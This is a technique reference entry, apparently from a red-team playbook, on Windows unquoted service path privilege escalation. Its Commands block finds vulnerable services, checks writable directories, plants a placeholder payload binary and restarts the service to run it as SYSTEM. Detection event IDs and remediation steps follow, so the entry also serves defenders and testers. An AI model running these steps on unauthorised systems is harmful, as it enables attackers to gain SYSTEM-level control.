---
id: PE-UNQUOTED-SERVICE-PATH
title: "Windows Unquoted Service Path"
category: privilege-escalation
attack: ["T1574.009"]
platforms: ["windows"]
tags: ["windows", "services", "powerup", "accesschk"]
tools: ["powerup", "winpeas", "accesschk", "sc"]
risk: medium
---
# Windows Unquoted Service Path

> **ATT&CK:** T1574.009 · **Category:** Privilege Escalation · **Platforms:** windows · **OPSEC risk:** medium

## Overview

When a Windows service's ImagePath contains spaces but is not wrapped in quotes, the Service Control Manager tokenises the path on spaces and tries each candidate executable in turn (e.g. C:\Program.exe before C:\Program Files\Vendor\svc.exe). If an attacker can write to an earlier directory in that path, they plant a binary that runs with the service's account (often SYSTEM) when the service starts. It is a quick win on legacy third-party software.

## Commands

```bash
# Classic finder for auto-start services with unquoted, non-Windows paths.
wmic service get name,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows\\" | findstr /i /v "\""
# PowerShell equivalent that works on modern hosts where wmic is removed.
Get-CimInstance Win32_Service | ? {$_.PathName -notmatch '^"' -and $_.PathName -match ' ' -and $_.PathName -notmatch 'C:\\Windows'} | fl Name,PathName,StartMode
# PowerUp enumerates unquoted-path services (also surfaced by Invoke-AllChecks).
Import-Module .\PowerUp.ps1; Get-UnquotedService
# Check whether an earlier directory in the path is writable by the current user.
accesschk.exe -uwdq "C:\Program Files\<VENDOR>\" /accepteula
# Drop the payload at the candidate path the SCM will try first.
copy <PAYLOAD>.exe "C:\Program Files\<VENDOR>\<FIRST_TOKEN>.exe"
# Restart the service (or reboot) so the planted binary executes as the service account.
sc stop <SERVICE> & sc start <SERVICE>
```

## Detection & OPSEC

Service creation/modification and restarts are logged in the System event log: Event ID 7045 (new service), 7034/7036 (service state changes) and 7000/7009 if the hijack binary misbehaves. Sysmon Event ID 1 shows an unexpected executable spawned from a non-standard path with a service parent (services.exe) as SYSTEM, and Event ID 11 captures the file write. The required service restart and the binary running from an odd location are the primary detections; EDR flags SYSTEM children launched from user-writable directories.

## Remediation

Quote all service ImagePath values in the registry (HKLM\SYSTEM\CurrentControlSet\Services\<svc>\ImagePath). Restrict write permissions on every directory that appears in service paths, especially the drive root and Program Files, so standard users cannot plant binaries. Run periodic PowerUp/winPEAS audits defensively, enable Sysmon with process-create and service logging, and alert on new/changed services and SYSTEM processes launched from writable paths.

## References

- https://attack.mitre.org/techniques/T1574/009/
- https://powersploit.readthedocs.io/en/latest/Privesc/Get-UnquotedService/
- https://book.hacktricks.xyz/windows-hardening/windows-local-privilege-escalation#unquoted-service-paths

